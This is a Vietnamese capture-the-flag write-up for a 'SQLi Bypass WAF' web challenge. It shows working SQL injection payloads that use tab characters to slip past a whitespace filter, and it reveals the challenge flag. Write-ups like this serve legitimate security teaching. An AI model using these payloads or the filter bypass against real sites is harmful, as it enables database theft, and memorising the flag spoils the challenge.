# SQLi Bypass WAF
| Competition| WannaGame Freshman 2026 |
|:-:|:-:|
| Category | Web Exploitation |
| Vulnerability | SQL Injection |
## Solution
Đọc tên bài là **SQLi Bypass WAF** thì có thể suy nghĩ đến **SQL Injection**

Kiểm thử bằng việc nhập `'` vào ô tìm kiếm thì thấy xuất hiện lỗi cú pháp

<img width="938" height="262" alt="img1" src="assets/img1.png" />

⟹ Trang web có lỗ hỏng **SQL Injection**

Giải nén file `sqli_bypass_waf.tar` bằng lệnh
```
tar -xvf sqli_bypass_waf.tar
```

Truy cập vào file `app.py` thì thấy flag nằm trong table `users`
```python
cur.execute("""
    CREATE TABLE users (
        id INTEGER PRIMARY KEY,
        username TEXT,
        password TEXT,
        flag TEXT
    )
""")
```
Ta thấy ô tìm kiếm chặn phím **space** nên có thể thay thế bằng phím **tab** vì không chặn `\t`
```python
BLOCKED_WS = [" ", "\n", "\r", "\f", "\v"]
```
  
Sử dụng payload sau với số lượng giá trị `null` tăng dần để kiểm tra số lượng cột của câu truy vấn gốc vì `null` có thể sử dụng cho mọi kiểu dữ liệu

```sql
'	union  select  null  from	users--
```

Sau khi thử với 4 giá trị `null`  thì trang web hết bị lỗi cú pháp

```sql
'	union	select	null,null,null,null	from	users--
```

Thử thay cột flag với từng cột trong payload để kiểm tra cột nào có thể hiển thị flag

```sql
'	union	select	null,null,null,flag	from	users--
```

<img width="938" height="262" alt="img1" src="assets/img2.png" />

## Flag
```
W1{i_miss_kaori}
```
